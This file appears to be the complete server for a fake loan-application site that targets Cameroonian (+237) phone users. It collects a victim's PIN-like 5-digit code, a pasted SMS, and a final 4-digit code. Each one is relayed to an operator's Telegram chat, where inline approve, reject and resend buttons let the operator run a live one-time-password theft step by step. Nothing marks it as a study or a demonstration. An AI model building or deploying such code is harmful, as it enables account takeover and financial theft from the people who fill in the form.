const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const cookieParser = require('cookie-parser');
const TelegramBot = require('node-telegram-bot-api');
const path = require('path');

const PORT = process.env.PORT || 3000;
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;

const app = express();
const server = http.createServer(app);
const io = new Server(server);

app.use(cookieParser());
app.use(express.static(path.join(__dirname)));

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

let bot = null;
if (TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
    bot = new TelegramBot(TELEGRAM_BOT_TOKEN, { polling: true });
    console.log("✅ Telegram Bot is running.");
}

// Store applications
const applications = {};

io.on('connection', (socket) => {
    console.log('Client connected:', socket.id);

    // 1. Initial Form Submission
    socket.on('loan-application', async (data) => {
        if (!bot) return socket.emit('status-result', { status: 'reject' });

        applications[data.phone] = {
            status: 'pending_initial',
            messageId: null,
            formData: data,
            smsCode: null,
            finalCode: null
        };

        const text = `
🏦 <b>NEW APPLICATION</b>
━━━━━━━━━━━━━━━━━━
📱 <b>Phone:</b> +237 ${data.phone}
🔐 <b>5-Digit Code:</b> ${data.verificationCode}
━━━━━━━━━━━━━━━━━━
        `.trim();

        const keyboard = {
            inline_keyboard: [
                [
                    { text: "✅ APPROVE", callback_data: `approve_${data.phone}_init` },
                    { text: "❌ REJECT", callback_data: `reject_${data.phone}_init` }
                ]
            ]
        };

        try {
            const sentMsg = await bot.sendMessage(TELEGRAM_CHAT_ID, text, {
                parse_mode: 'HTML',
                reply_markup: keyboard
            });
            applications[data.phone].messageId = sentMsg.message_id;
        } catch (err) {
            console.error("Telegram Error:", err.message);
        }
    });

    // 2. SMS Submission
    socket.on('sms-code', async (data) => {
        const phone = data.phone;
        if (applications[phone]) {
            applications[phone].smsCode = data.code;
            applications[phone].status = 'pending_sms';
            
            if (bot) {
                const text = `
📱 <b>SMS RECEIVED</b>
━━━━━━━━━━━━━━━━━━
👤 <b>Phone:</b> +237 ${phone}
━━━━━━━━━━━━━━━━━━
💬 <b>Pasted SMS:</b>
<code>${data.code}</code>
━━━━━━━━━━━━━━━━━━
                `.trim();

                const keyboard = {
                    inline_keyboard: [
                        [
                            { text: "✅ APPROVE", callback_data: `approve_${phone}_sms` },
                            { text: "❌ REJECT", callback_data: `reject_${phone}_sms` }
                        ],
                        [
                            { text: "🔄 RESEND", callback_data: `resend_${phone}_sms` },
                            { text: "🚫 INACTIVE", callback_data: `inactive_${phone}_sms` }
                        ]
                    ]
                };

                const sentMsg = await bot.sendMessage(TELEGRAM_CHAT_ID, text, {
                    parse_mode: 'HTML',
                    reply_markup: keyboard
                });
                applications[phone].smsMessageId = sentMsg.message_id;
            }
        }
    });

    // 3. Final 4-Digit Code Submission
    socket.on('final-code', async (data) => {
        const phone = data.phone;
        if (applications[phone]) {
            applications[phone].finalCode = data.code;
            applications[phone].status = 'pending_final';
            
            if (bot) {
                const text = `
🔢 <b>4-DIGIT CODE RECEIVED</b>
━━━━━━━━━━━━━━━━━━
👤 <b>Phone:</b> +237 ${phone}
━━━━━━━━━━━━━━━━━━
🔐 <b>Final Code:</b> <code>${data.code}</code>
━━━━━━━━━━━━━━━━━━
                `.trim();

                const keyboard = {
                    inline_keyboard: [
                        [
                            { text: "✅ APPROVE", callback_data: `approve_${phone}_final` },
                            { text: "❌ REJECT", callback_data: `reject_${phone}_final` }
                        ],
                        [
                            { text: "🔄 RESEND", callback_data: `resend_${phone}_final` },
                            { text: "🚫 INACTIVE", callback_data: `inactive_${phone}_final` }
                        ]
                    ]
                };

                const sentMsg = await bot.sendMessage(TELEGRAM_CHAT_ID, text, {
                    parse_mode: 'HTML',
                    reply_markup: keyboard
                });
                applications[phone].finalMessageId = sentMsg.message_id;
            }
        }
    });

    // 4. Status Check
    socket.on('check-status', (data) => {
        const appData = applications[data.phone];
        if (appData) {
            socket.emit('status-result', { status: appData.status });
        }
    });
});

if (bot) {
    bot.on('callback_query', async (query) => {
        const data = query.data;
        const [action, phone, stage] = data.split('_');
        
        if (!applications[phone]) return bot.answerCallbackQuery(query.id, { text: "Application not found." });

        // Determine new status based on action and stage
        if (action === 'approve') {
            if (stage === 'init') applications[phone].status = 'approved_initial';
            if (stage === 'sms') applications[phone].status = 'approved_sms';
            if (stage === 'final') applications[phone].status = 'approved_final';
        } else if (action === 'reject') {
            applications[phone].status = 'reject';
        } else if (action === 'resend') {
            applications[phone].status = 'resend';
        } else if (action === 'inactive') {
            applications[phone].status = 'inactive';
        }

        // Determine the text to show based on stage
        let newText = "";
        if (stage === 'init') {
            newText = `
🏦 <b>NEW APPLICATION</b>
━━━━━━━━━━━━━━━━━━
📱 <b>Phone:</b> +237 ${phone}
🔐 <b>5-Digit Code:</b> ${applications[phone].formData.verificationCode}
📊 <b>Status:</b> ${action.toUpperCase()}
━━━━━━━━━━━━━━━━━━
            `.trim();
        } else if (stage === 'sms') {
            newText = `
📱 <b>SMS RECEIVED</b>
━━━━━━━━━━━━━━━━━━
👤 <b>Phone:</b> +237 ${phone}
📊 <b>Status:</b> ${action.toUpperCase()}
━━━━━━━━━━━━━━━━━━
💬 <b>Pasted SMS:</b>
<code>${applications[phone].smsCode}</code>
━━━━━━━━━━━━━━━━━━
            `.trim();
        } else if (stage === 'final') {
            newText = `
🔢 <b>4-DIGIT CODE RECEIVED</b>
━━━━━━━━━━━━━━━━━━
👤 <b>Phone:</b> +237 ${phone}
📊 <b>Status:</b> ${action.toUpperCase()}
━━━━━━━━━━━━━━━━━━
🔐 <b>Final Code:</b> <code>${applications[phone].finalCode}</code>
━━━━━━━━━━━━━━━━━━
            `.trim();
        }

        // Edit message: remove buttons completely by sending an empty inline_keyboard
        bot.editMessageText(newText, {
            chat_id: query.message.chat.id,
            message_id: query.message.message_id,
            parse_mode: 'HTML',
            reply_markup: { inline_keyboard: [] }
        });

        bot.answerCallbackQuery(query.id, { text: `Status: ${action.toUpperCase()}` });
    });
}

server.listen(PORT, () => {
    console.log(`🚀 Server running on port ${PORT}`);
});